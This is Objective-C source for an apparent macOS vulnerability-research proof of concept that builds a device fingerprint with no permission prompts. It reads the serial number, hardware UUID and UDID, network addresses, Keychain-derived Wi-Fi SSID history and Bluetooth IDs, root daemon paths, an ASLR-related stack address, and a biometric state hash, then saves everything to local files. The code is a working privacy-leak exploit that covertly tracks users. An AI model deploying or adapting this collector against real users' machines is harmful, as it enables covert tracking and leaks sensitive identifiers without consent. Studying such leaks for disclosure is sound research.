// device_fingerprint.m — Combined device fingerprint from all unprivileged info leaks
// Phase 36.3: Aggregates findings from Phases 16, 19, 20, 21, 29, 30, 34, 35
// NO TCC prompts, NO entitlements, NO elevated privileges required
#import <Foundation/Foundation.h>
#import <SystemConfiguration/SystemConfiguration.h>
#import <Security/Security.h>
#import <CommonCrypto/CommonDigest.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>

// Forward declarations for IOReport (loaded dynamically)
typedef void *IOReportSubscriptionRef;

@interface FingerprintCollector : NSObject
@property (nonatomic, strong) NSMutableDictionary *data;
@property (nonatomic, strong) NSMutableArray *sources;
- (void)collect;
- (NSString *)computeFingerprint;
- (void)saveToPath:(NSString *)path;
@end

@implementation FingerprintCollector

- (instancetype)init {
    self = [super init];
    _data = [NSMutableDictionary new];
    _sources = [NSMutableArray new];
    return self;
}

- (void)addSource:(NSString *)source key:(NSString *)key value:(id)value {
    if (value) {
        _data[key] = value;
        [_sources addObject:@{@"source": source, @"key": key}];
    }
}

#pragma mark - system_profiler data (Phase 34.1)

- (void)collectSystemProfiler {
    printf("[1/8] system_profiler...\n");

    // Hardware UUID, serial, model via IOKit (faster than spawning system_profiler)
    io_service_t platformExpert = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("IOPlatformExpertDevice"));
    if (platformExpert) {
        CFTypeRef serial = IORegistryEntryCreateCFProperty(platformExpert,
            CFSTR(kIOPlatformSerialNumberKey), kCFAllocatorDefault, 0);
        if (serial) {
            [self addSource:@"IOKit" key:@"serial" value:(__bridge_transfer NSString *)serial];
        }

        CFTypeRef uuid = IORegistryEntryCreateCFProperty(platformExpert,
            CFSTR(kIOPlatformUUIDKey), kCFAllocatorDefault, 0);
        if (uuid) {
            [self addSource:@"IOKit" key:@"hardware_uuid" value:(__bridge_transfer NSString *)uuid];
        }

        CFTypeRef model = IORegistryEntryCreateCFProperty(platformExpert,
            CFSTR("model"), kCFAllocatorDefault, 0);
        if (model) {
            NSData *modelData = (__bridge_transfer NSData *)model;
            NSString *modelStr = [[NSString alloc] initWithData:modelData encoding:NSUTF8StringEncoding];
            [self addSource:@"IOKit" key:@"model" value:modelStr];
        }

        CFTypeRef boardId = IORegistryEntryCreateCFProperty(platformExpert,
            CFSTR("board-id"), kCFAllocatorDefault, 0);
        if (boardId) {
            NSData *bid = (__bridge_transfer NSData *)boardId;
            NSString *bidStr = [[NSString alloc] initWithData:bid encoding:NSUTF8StringEncoding];
            [self addSource:@"IOKit" key:@"board_id" value:bidStr];
        }

        IOObjectRelease(platformExpert);
    }

    // Provisioning UDID via ioreg
    FILE *fp = popen("ioreg -d2 -c IOPlatformExpertDevice | grep IOPlatformUDID 2>/dev/null", "r");
    if (fp) {
        char buf[512];
        if (fgets(buf, sizeof(buf), fp)) {
            NSString *line = [NSString stringWithUTF8String:buf];
            NSRange eq = [line rangeOfString:@"= \""];
            if (eq.location != NSNotFound) {
                NSString *udid = [[line substringFromIndex:eq.location + 3]
                    stringByTrimmingCharactersInSet:[NSCharacterSet characterSetWithCharactersInString:@"\"\n "]];
                [self addSource:@"IORegistry" key:@"udid" value:udid];
            }
        }
        pclose(fp);
    }
}

#pragma mark - Network info via SCDynamicStore (Phase 16.3, 19.1)

- (void)collectNetwork {
    printf("[2/8] SCDynamicStore network...\n");

    SCDynamicStoreRef store = SCDynamicStoreCreate(NULL, CFSTR("fingerprint"), NULL, NULL);
    if (!store) return;

    // Connected BSSID from CachedScanRecord
    CFPropertyListRef scanRecord = SCDynamicStoreCopyValue(store,
        CFSTR("State:/Network/Interface/en0/AirPort/CachedScanRecord"));
    if (scanRecord) {
        // Extract BSSID if available
        if (CFGetTypeID(scanRecord) == CFDataGetTypeID()) {
            // It's an NSKeyedArchiver bplist, extract BSSID from it
            NSData *data = (__bridge NSData *)scanRecord;
            [self addSource:@"SCDynamicStore" key:@"scan_record_size" value:@(data.length)];
        }
        CFRelease(scanRecord);
    }

    // Router IP
    CFPropertyListRef routerInfo = SCDynamicStoreCopyValue(store,
        CFSTR("State:/Network/Interface/en0/IPv4"));
    if (routerInfo && CFGetTypeID(routerInfo) == CFDictionaryGetTypeID()) {
        NSDictionary *d = (__bridge NSDictionary *)routerInfo;
        [self addSource:@"SCDynamicStore" key:@"router_ip" value:d[@"Router"]];
        NSArray *addrs = d[@"Addresses"];
        if (addrs.count > 0) [self addSource:@"SCDynamicStore" key:@"local_ip" value:addrs[0]];
        CFRelease(routerInfo);
    }

    // DNS config
    CFPropertyListRef dns = SCDynamicStoreCopyValue(store,
        CFSTR("State:/Network/Global/DNS"));
    if (dns && CFGetTypeID(dns) == CFDictionaryGetTypeID()) {
        NSDictionary *d = (__bridge NSDictionary *)dns;
        [self addSource:@"SCDynamicStore" key:@"dns_servers" value:d[@"ServerAddresses"]];
        CFRelease(dns);
    }

    // Computer name
    CFStringRef compName = SCDynamicStoreCopyComputerName(store, NULL);
    if (compName) {
        [self addSource:@"SCDynamicStore" key:@"computer_name"
              value:(__bridge_transfer NSString *)compName];
    }

    CFRelease(store);
}

#pragma mark - Keychain metadata (Phase 35.1)

- (void)collectKeychain {
    printf("[3/8] Keychain metadata...\n");

    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
        (__bridge id)kSecReturnAttributes: @YES,
    };

    CFTypeRef result = NULL;
    OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, &result);
    if (status == errSecSuccess && result) {
        NSArray *items = (__bridge_transfer NSArray *)result;
        [self addSource:@"Keychain" key:@"generic_password_count" value:@(items.count)];

        // Extract WiFi SSIDs (service names starting with com.apple.network.wlan.ssid)
        NSMutableArray *ssids = [NSMutableArray new];
        NSMutableArray *btDevices = [NSMutableArray new];
        for (NSDictionary *item in items) {
            NSString *service = item[(__bridge id)kSecAttrService];
            NSString *label = item[(__bridge id)kSecAttrLabel];
            NSString *account = item[(__bridge id)kSecAttrAccount];

            if ([service hasPrefix:@"AirPort"]) {
                if (label) [ssids addObject:label];
            }
            if ([service containsString:@"Bluetooth"] || [service containsString:@"BLE"]) {
                if (account) [btDevices addObject:account];
            }
        }
        if (ssids.count > 0) [self addSource:@"Keychain" key:@"wifi_ssid_history" value:ssids];
        if (btDevices.count > 0) [self addSource:@"Keychain" key:@"bt_device_ids" value:btDevices];
    }
}

#pragma mark - Sysctl hardware info (Phase 26.2)

- (void)collectSysctl {
    printf("[4/8] Sysctl hardware...\n");

    // hw.model, hw.machine, hw.ncpu, kern.hostname, kern.osversion
    char buf[256];
    size_t len;

    len = sizeof(buf);
    if (sysctlbyname("hw.model", buf, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"hw_model" value:[NSString stringWithUTF8String:buf]];

    len = sizeof(buf);
    if (sysctlbyname("hw.machine", buf, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"hw_machine" value:[NSString stringWithUTF8String:buf]];

    int ncpu;
    len = sizeof(ncpu);
    if (sysctlbyname("hw.ncpu", &ncpu, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"ncpu" value:@(ncpu)];

    int64_t memsize;
    len = sizeof(memsize);
    if (sysctlbyname("hw.memsize", &memsize, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"memsize" value:@(memsize)];

    len = sizeof(buf);
    if (sysctlbyname("kern.hostname", buf, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"hostname" value:[NSString stringWithUTF8String:buf]];

    len = sizeof(buf);
    if (sysctlbyname("kern.osversion", buf, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"os_build" value:[NSString stringWithUTF8String:buf]];

    len = sizeof(buf);
    if (sysctlbyname("kern.osproductversion", buf, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"os_version" value:[NSString stringWithUTF8String:buf]];

    // kern.usrstack64 — partial ASLR leak
    uint64_t usrstack;
    len = sizeof(usrstack);
    if (sysctlbyname("kern.usrstack64", &usrstack, &len, NULL, 0) == 0)
        [self addSource:@"sysctl" key:@"usrstack64" value:[NSString stringWithFormat:@"0x%llx", usrstack]];
}

#pragma mark - Bonjour network topology (Phase 30.1)

- (void)collectBonjour {
    printf("[5/8] Bonjour services...\n");

    // Quick scan for AirPlay and companion-link
    NSNetServiceBrowser *browser = [[NSNetServiceBrowser alloc] init];
    // Use synchronous DNS-SD approach instead
    NSMutableArray *services = [NSMutableArray new];

    // Use dns-sd via command line for speed
    FILE *fp = popen("dns-sd -Z _airplay._tcp local. 2>&1 & PID=$!; sleep 2; kill $PID 2>/dev/null; wait $PID 2>/dev/null", "r");
    if (fp) {
        char buf[1024];
        int count = 0;
        while (fgets(buf, sizeof(buf), fp) && count < 20) {
            NSString *line = [NSString stringWithUTF8String:buf];
            if ([line containsString:@"SRV"] || [line containsString:@"TXT"]) {
                [services addObject:[line stringByTrimmingCharactersInSet:
                    [NSCharacterSet whitespaceAndNewlineCharacterSet]]];
                count++;
            }
        }
        pclose(fp);
    }
    if (services.count > 0) {
        [self addSource:@"Bonjour" key:@"airplay_services" value:@(services.count)];
    }
}

#pragma mark - Process inventory (Phase 35.4)

- (void)collectProcesses {
    printf("[6/8] Process inventory...\n");

    int mib[3] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL};
    size_t len = 0;
    sysctl(mib, 3, NULL, &len, NULL, 0);
    struct kinfo_proc *procs = malloc(len);
    if (sysctl(mib, 3, procs, &len, NULL, 0) == 0) {
        int nprocs = (int)(len / sizeof(struct kinfo_proc));
        [self addSource:@"sysctl" key:@"process_count" value:@(nprocs)];

        // Count unique UIDs
        NSMutableSet *uids = [NSMutableSet new];
        NSMutableSet *rootDaemons = [NSMutableSet new];
        for (int i = 0; i < nprocs; i++) {
            [uids addObject:@(procs[i].kp_eproc.e_ucred.cr_uid)];
            if (procs[i].kp_eproc.e_ucred.cr_uid == 0) {
                char path[PROC_PIDPATHINFO_MAXSIZE];
                if (proc_pidpath(procs[i].kp_proc.p_pid, path, sizeof(path)) > 0) {
                    [rootDaemons addObject:[NSString stringWithUTF8String:path]];
                }
            }
        }
        [self addSource:@"sysctl" key:@"unique_uids" value:@(uids.count)];
        [self addSource:@"sysctl" key:@"root_daemon_count" value:@(rootDaemons.count)];
    }
    free(procs);
}

#pragma mark - Spotlight app inventory (Phase 35.3)

- (void)collectSpotlight {
    printf("[7/8] Spotlight apps...\n");

    // Count installed applications via Spotlight
    FILE *fp = popen("mdfind 'kMDItemContentType == com.apple.application-bundle' 2>/dev/null | wc -l", "r");
    if (fp) {
        char buf[64];
        if (fgets(buf, sizeof(buf), fp)) {
            int count = atoi(buf);
            [self addSource:@"Spotlight" key:@"app_count" value:@(count)];
        }
        pclose(fp);
    }
}

#pragma mark - Biometric and LAContext (Phase 20.3)

- (void)collectBiometric {
    printf("[8/8] Biometric hash...\n");

    // LAContext biometric hash — requires linking LocalAuthentication
    // Use class introspection instead
    Class laClass = NSClassFromString(@"LAContext");
    if (laClass) {
        id context = [[laClass alloc] init];
        // Get domainState via KVC
        @try {
            id domainState = [context valueForKeyPath:@"evaluatedPolicyDomainState"];
            if ([domainState isKindOfClass:[NSData class]]) {
                NSData *hash = (NSData *)domainState;
                NSMutableString *hexStr = [NSMutableString new];
                const uint8_t *bytes = hash.bytes;
                for (NSUInteger i = 0; i < hash.length; i++) {
                    [hexStr appendFormat:@"%02x", bytes[i]];
                }
                [self addSource:@"LAContext" key:@"biometric_hash" value:hexStr];
            }
        } @catch (NSException *e) {
            // May not be available
        }
    }
}

#pragma mark - Fingerprint computation

- (void)collect {
    [self collectSystemProfiler];
    [self collectNetwork];
    [self collectKeychain];
    [self collectSysctl];
    [self collectBonjour];
    [self collectProcesses];
    [self collectSpotlight];
    [self collectBiometric];
}

- (NSString *)computeFingerprint {
    // Sort keys for deterministic hashing
    NSArray *sortedKeys = [self.data.allKeys sortedArrayUsingSelector:@selector(compare:)];
    NSMutableString *canonical = [NSMutableString new];
    for (NSString *key in sortedKeys) {
        [canonical appendFormat:@"%@=%@\n", key, self.data[key]];
    }

    // SHA-256
    unsigned char hash[CC_SHA256_DIGEST_LENGTH];
    NSData *canonicalData = [canonical dataUsingEncoding:NSUTF8StringEncoding];
    CC_SHA256(canonicalData.bytes, (CC_LONG)canonicalData.length, hash);

    NSMutableString *fingerprint = [NSMutableString new];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) {
        [fingerprint appendFormat:@"%02x", hash[i]];
    }
    return fingerprint;
}

- (void)saveToPath:(NSString *)path {
    NSMutableString *output = [NSMutableString new];
    [output appendString:@"=== macOS Device Fingerprint (No Permissions Required) ===\n"];
    [output appendFormat:@"Date: %@\n", [NSDate date]];
    [output appendFormat:@"Fingerprint: %@\n\n", [self computeFingerprint]];

    // Group by source
    NSMutableDictionary *bySource = [NSMutableDictionary new];
    for (NSDictionary *s in self.sources) {
        NSString *src = s[@"source"];
        if (!bySource[src]) bySource[src] = [NSMutableArray new];
        [bySource[src] addObject:s[@"key"]];
    }

    int totalBits = 0;
    for (NSString *source in [bySource.allKeys sortedArrayUsingSelector:@selector(compare:)]) {
        [output appendFormat:@"--- %@ ---\n", source];
        for (NSString *key in bySource[source]) {
            id value = self.data[key];
            NSString *display;
            if ([value isKindOfClass:[NSArray class]]) {
                display = [NSString stringWithFormat:@"[%lu items] %@",
                    (unsigned long)[value count], [value componentsJoinedByString:@", "]];
            } else {
                display = [value description];
            }
            [output appendFormat:@"  %-30s = %@\n", key.UTF8String, display];

            // Estimate entropy bits
            if ([value isKindOfClass:[NSString class]]) {
                NSString *s = (NSString *)value;
                if (s.length >= 32) totalBits += 128;     // UUIDs, hashes
                else if (s.length >= 10) totalBits += 40;  // serials
                else totalBits += 8;
            } else if ([value isKindOfClass:[NSNumber class]]) {
                totalBits += 10;
            } else if ([value isKindOfClass:[NSArray class]]) {
                totalBits += [(NSArray *)value count] * 20;
            }
        }
        [output appendString:@"\n"];
    }

    [output appendFormat:@"--- Entropy Estimate ---\n"];
    [output appendFormat:@"Total data points: %lu\n", (unsigned long)self.data.count];
    [output appendFormat:@"Source categories: %lu\n", (unsigned long)bySource.count];
    [output appendFormat:@"Estimated entropy: ~%d bits\n", totalBits];
    [output appendFormat:@"Fingerprint uniqueness: %s\n",
        totalBits > 100 ? "GLOBALLY UNIQUE" :
        totalBits > 50 ? "Highly distinctive" : "Moderately distinctive"];

    [output writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:nil];
    printf("%s", output.UTF8String);
}

@end

int main(void) {
    @autoreleasepool {
        printf("=== Combined Device Fingerprint — No Permissions Required ===\n\n");

        FingerprintCollector *collector = [[FingerprintCollector alloc] init];
        [collector collect];

        NSString *fingerprint = [collector computeFingerprint];
        printf("\n========================================\n");
        printf("DEVICE FINGERPRINT: %s\n", fingerprint.UTF8String);
        printf("========================================\n\n");

        NSString *outPath = @"/Users/dmaynor/code/apple-vuln-research/artifacts/fingerprint-probe/device-fingerprint.txt";
        [[NSFileManager defaultManager] createDirectoryAtPath:
            @"/Users/dmaynor/code/apple-vuln-research/artifacts/fingerprint-probe"
            withIntermediateDirectories:YES attributes:nil error:nil];
        [collector saveToPath:outPath];

        // Also save raw JSON
        NSError *err;
        NSData *json = [NSJSONSerialization dataWithJSONObject:collector.data
            options:NSJSONWritingPrettyPrinted|NSJSONWritingSortedKeys error:&err];
        if (json) {
            [json writeToFile:@"/Users/dmaynor/code/apple-vuln-research/artifacts/fingerprint-probe/fingerprint-data.json"
                   atomically:YES];
        }

        printf("Saved to: artifacts/fingerprint-probe/\n");
    }
    return 0;
}
